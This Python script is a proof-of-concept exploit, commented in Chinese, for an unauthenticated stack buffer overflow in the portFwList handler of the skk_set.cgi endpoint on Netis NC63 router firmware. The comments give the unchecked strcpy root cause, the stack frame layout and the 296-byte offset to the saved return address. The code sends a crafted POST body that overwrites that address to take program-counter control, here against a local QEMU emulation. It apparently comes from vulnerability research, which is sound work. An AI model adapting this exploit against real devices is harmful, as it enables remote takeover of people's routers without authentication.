#!/usr/bin/env python3
# FIND-0007 PoC — Netis NC63 V3.0.0.3327 skk_set 动作 portFwList 栈溢出（PC 控制）
# CWE-121 · 未认证 · POST body 输入
#
# 根因: FUN_004123c4 (MAP[22] = portFwList) 对 ipAddr/proto/extPort/intPort/comment
#       连续 5 次 strcpy 进 128B 栈缓冲，无任何长度检查。
# 帧:   $sp -= 0x180; 缓冲 A = $fp+0x54 (128B), 缓冲 B = $fp+0xd4 (128B),
#       缓冲 C = $fp+0x154 (36B); saved $fp @ $fp+0x178, saved $ra @ $fp+0x17c
#       ⇒ saved $ra 距缓冲 A 起点 296 字节（saved $fp 292）
#
# 用法: python3 poc_find0007_portfw.py [payload_len]
#   payload_len 默认 300 (=292 填充 + "CCCC"(saved fp) + "DDDD"(saved ra))
# 预期: QEMU 串口出现  epc = 44444444 / BadVA = 44444444 / do_exit code:11
import socket
import sys

HOST = "127.0.0.1"
PORT = 19080

n = int(sys.argv[1]) if len(sys.argv) > 1 else 300
if n >= 300:
    payload = b"A" * 292 + b"CCCC" + b"DDDD" + b"A" * (n - 300)
else:
    payload = b"A" * n

body = (b"portFwList=add&ipAddr=" + payload +
        b"&proto=1&extPort=1&intPort=1&comment=QQ==")

req = (
    b"POST /cgi-bin/skk_set.cgi HTTP/1.0\r\n"
    b"Host: " + HOST.encode() + b"\r\n"
    b"Content-Type: application/x-www-form-urlencoded\r\n"
    b"Content-Length: " + str(len(body)).encode() + b"\r\n\r\n" + body
)

s = socket.create_connection((HOST, PORT), timeout=25)
s.sendall(req)
try:
    print("response:", s.recv(256)[:160])
except socket.timeout:
    print("response: <timeout> (CGI 可能已崩溃)")
s.close()
print(f"payload: ipAddr={n}B (saved $ra 偏移 296), total body={len(body)}B")
